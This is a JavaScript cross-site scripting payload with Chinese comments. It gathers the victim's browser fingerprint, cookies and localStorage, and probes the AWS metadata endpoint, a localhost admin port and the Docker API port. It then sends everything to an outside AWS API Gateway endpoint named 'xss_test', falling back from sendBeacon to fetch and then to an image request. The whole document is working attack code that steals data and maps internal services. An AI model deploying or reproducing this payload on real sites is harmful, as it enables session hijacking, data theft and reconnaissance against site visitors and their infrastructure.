(async function() {
    // 1. 收集基础浏览器环境指纹
    const info = {
        trigger_time: new Date().toISOString(),
        url: window.location.href,
        referrer: document.referrer,
        user_agent: navigator.userAgent,
        platform: navigator.platform,
        languages: navigator.languages,
        screen_resolution: `${window.screen.width}x${window.screen.height}`,
        document_cookie: document.cookie || "Empty (Possibly HttpOnly or Sandbox)",
        local_storage: JSON.stringify(localStorage) || "Empty"
    };

    // 2. 尝试探测内网敏感地址（如 AWS 元数据、本地环回口）
    const targets = {
        aws_metadata: "http://169.254.169.254/latest/meta-data/",
        localhost_admin: "http://127.0.0.1:8080",
        localhost_docker: "http://127.0.0.1:2375"
    };

    info.probe_results = {};

    // 遍历探测目标
    for (const [key, url] of Object.entries(targets)) {
        try {
            // 设置 1.5 秒超时，防止无响应挂起脚本
            const controller = new AbortController();
            const id = setTimeout(() => controller.abort(), 1500);

            const response = await fetch(url, { 
                method: 'GET', 
                signal: controller.signal,
                mode: 'no-cors' // 避免 CORS 拦截导致探测直接中断
            });
            
            clearTimeout(id);
            info.probe_results[key] = `Accessible (Status: ${response.type})`;
        } catch (err) {
            info.probe_results[key] = `Blocked/Timeout (${err.message})`;
        }
    }

    // 3. 数据安全带出 (优先使用 sendBeacon 异步发送，防止页面关闭导致发送失败)
    const exfilUrl = 'https://hrdtobc1y2.execute-api.us-east-1.amazonaws.com/default/xss_test';
    const payloadString = JSON.stringify(info);

    if (navigator.sendBeacon) {
        navigator.sendBeacon(exfilUrl, payloadString);
    } else {
        // 降级使用 fetch POST
        fetch(exfilUrl, {
            method: 'POST',
            body: payloadString,
            headers: { 'Content-Type': 'application/json' }
        }).catch(() => {
            // 最终降级：如果 POST 均受限，使用传统图片 GET 带出关键基础数据
            new Image().src = exfilUrl + '?data=' + encodeURIComponent(JSON.stringify({
                ua: info.user_agent,
                cookie_len: info.document_cookie.length,
                aws: info.probe_results.aws_metadata
            }));
        });
    }
})();
